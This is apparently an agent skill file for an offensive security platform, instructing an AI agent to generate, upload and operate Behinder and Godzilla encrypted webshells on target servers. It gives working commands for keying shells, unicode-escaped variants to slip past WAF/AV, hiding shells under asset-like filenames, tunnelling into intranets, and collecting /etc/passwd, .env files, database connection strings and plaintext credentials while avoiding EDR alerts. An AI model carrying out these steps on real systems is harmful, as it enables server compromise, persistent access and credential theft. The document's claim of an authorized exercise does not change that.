---
name: webshell-toolkit
description: Startup and usage of Behinder / Godzilla / AntSword, for uploading and managing WebShells, maintaining access, and operating the target server
whenToUse: An upload point/file write/command execution is already obtained and a WebShell needs to be dropped and operated
role: exploit
enabled: true
---

# WebShell toolkit (already in place)

Directory `$DSH_HOME/redteam/toolkit/`; Java 25 is installed.

## Iron rule: what gets dropped must be a Behinder shell / Godzilla shell (encrypted shell)

**The user will connect to this entry point directly with the Behinder/Godzilla client from the console**, so:
- **By default only drop Behinder or Godzilla encrypted shells**, and persist `shell_type` + `pass_key` (`redteam_webshell_add`).
- **One-liner shells (`?cmd=`)/custom shells/in-memory shells do not count as delivery**: the user cannot connect or operate them interactively. They may only serve as a **temporary relay** (e.g. only to deliver the real shell or build a tunnel), and the note must state "temporary relay, not a delivery entry point".
- Generating a Godzilla shell with the GUI requires a person present; **prefer the "generate a Behinder shell without a GUI" method below** — one command produces a deliverable shell.

## Generating a Behinder shell without a GUI (recommended, scriptable)

A Behinder shell just writes the key into the template: key = `md5(connection password)[:16]`. The repo ships templates at:
`$DSH_HOME/redteam/toolkit/Behinder/server/{shell.jsp,shell.jspx,shell_java9.jsp,shell.php,shell.aspx,shell.ashx,shell.asp}`

```bash
TK=$DSH_HOME/redteam/toolkit
PASS='Rt@2026#xz'                       # connection password (generate randomly; do not use rebeyond)
KEY=$(printf '%s' "$PASS" | md5sum | cut -c1-16)   # Behinder requires the first 16 chars of the 32-char md5
# JSP: replace the key in the template
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.jsp > /tmp/rt-shell.jsp
# PHP: same idea (template variable name is $key)
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.php > /tmp/rt-shell.php
echo "连接密码 $PASS ｜ 密钥 $KEY"      # prints 连接密码 = "connection password" and 密钥 = "key"; both must be written into runs/ and redteam_webshell_add
```

- The default key `e45e329feb5d925b` = `md5("rebeyond")[:16]` (that is what the comment in the template means) — **you must change it to your own password**; using the default password is handing the shell to the defenders.
- When the target has a WAF/AV, use the unicode-escaped variant `shell_uni.jsp`: the key is also in escaped form, so replace it character by character as `\\u00xx` (can be generated with python).
- Verified: the seven templates `shell.jsp / shell.jspx / shell_java9.jsp / shell.php / shell.aspx / shell.ashx / shell.asp` can all have their key swapped with that single `sed` command above.

Godzilla shell (when a GUI is needed):
```bash
DISPLAY=:10.0 java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar
# Manage → Generate: payload java/jsp, encryptor Java_AES_BASE64, random password and key → upload after generating
```

## After uploading you must verify "the user can connect"
1. `curl -s -o /dev/null -w '%{http_code}' "https://target/upload/x.jsp"` → expect 200 (**do not test with a GET carrying a cmd parameter**; Behinder/Godzilla shells do not respond to plaintext commands).
2. Create a new connection in the Behinder or Godzilla GUI (URL + connection password) and click "Test connection" → it only counts as successful once it connects; after that use the virtual terminal to run `id/whoami`.
3. Persist everything: `url`, `shell_type=behinder|godzilla`, `pass_key=<connection password>`, `privilege`, `secret_ref` (evidence file); then **immediately build a suo5 tunnel** (skill `suo5-tunnel`).

## Tool overview

| Tool | Startup command | Description |
|---|---|---|
| Behinder v4.1 | `java -jar $DSH_HOME/redteam/toolkit/Behinder/Behinder.jar` | AES-encrypted traffic; JSP/PHP/ASPX |
| Godzilla v4.0.1 | `java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar` | Fully encrypted payloads for JSP/PHP/ASPX |
| AntSword | `$DSH_HOME/redteam/toolkit/AntSword/AntSword-Loader-v4.0.3-linux-x64/AntSword` | On first launch select the source directory `antSword-2.1.16` |
| suo5 tunnel | `./suo5-linux-amd64` | See skill `suo5-tunnel` |

## Typical flow (authorized exercise)
1. **Determine the write point**: upload vulnerability / arbitrary file write / admin plugin upload / template write / database file write (`INTO OUTFILE`).
2. **Generate the payload**: pick JSP/JSPX/PHP/ASPX per the target language (see "generate a Behinder shell without a GUI" above); generate the password randomly and record it in `runs/`.
3. **Upload and access**: `curl -s "https://target.example.com/upload/x.jsp"` to confirm a 200 return; do not put the shell on an obvious path (such as `/shell.jsp`) — use a random filename styled like the static assets.
4. **Connection management**: add the URL + password in the tool and test the connection; once successful, run commands with the "virtual terminal".
5. **Maintenance and exploitation**:
   - Collect `id/whoami/hostname/uname -a`, system accounts, intranet IPs, routes.
   - **Immediately start a suo5 tunnel into the intranet** (skill `suo5-tunnel`; this is the standard channel for intranet breakthrough).
   - Grab sensitive files: `/etc/passwd`, configs, `.env`, source, database connection strings → store in `runs/`.
6. **Persistence**:
   - `redteam_webshell_add` (url / **shell_type** / **pass_key** / privilege / secret_ref)
   - `redteam_access_add` (host/account/method webshell/privilege/session reference)
   - `redteam_vuln_update` to set the entry vulnerability to `exploited`
   - `redteam_http_evidence_add` to save the upload request and the shell access request
   - `redteam_chain_add` (stage=exploit/access)

## Command execution (only for temporary relaying)
If you only need one-off command execution, prefer the existing RCE or tunnel directly; there is no need to drop a one-liner shell:
```bash
# Example: pass a parameter to execute via a temporary one-liner shell (delete after use; not a delivery entry point)
curl -s "https://target.example.com/upload/x.jsp?cmd=id"
# Behinder/Godzilla are GUI tools; from the command line, a suo5 tunnel + regular tools is less trouble
```

## Notes
- A generated shell may only be uploaded to **this authorized exercise's target**; clean up as needed afterwards (delete files, restore the original state).
- The tool GUIs need a graphical session (`DISPLAY=:10.0` is available).
- Persist credentials with `redteam_credential_add`: **write the plaintext into `secret_value`** (the panel displays it directly for easy reuse), and also write the evidence file into `runs/` and reference it in `secret_ref`. The asset database lives only on this machine — do not take the database or its exports away.
- The target may have EDR/AV: first test whether the shell stays alive, to avoid repeatedly dropping it and triggering alerts; if dropping fails, switch language/encoding (JSP→JSPX→PHP) or switch upload point.
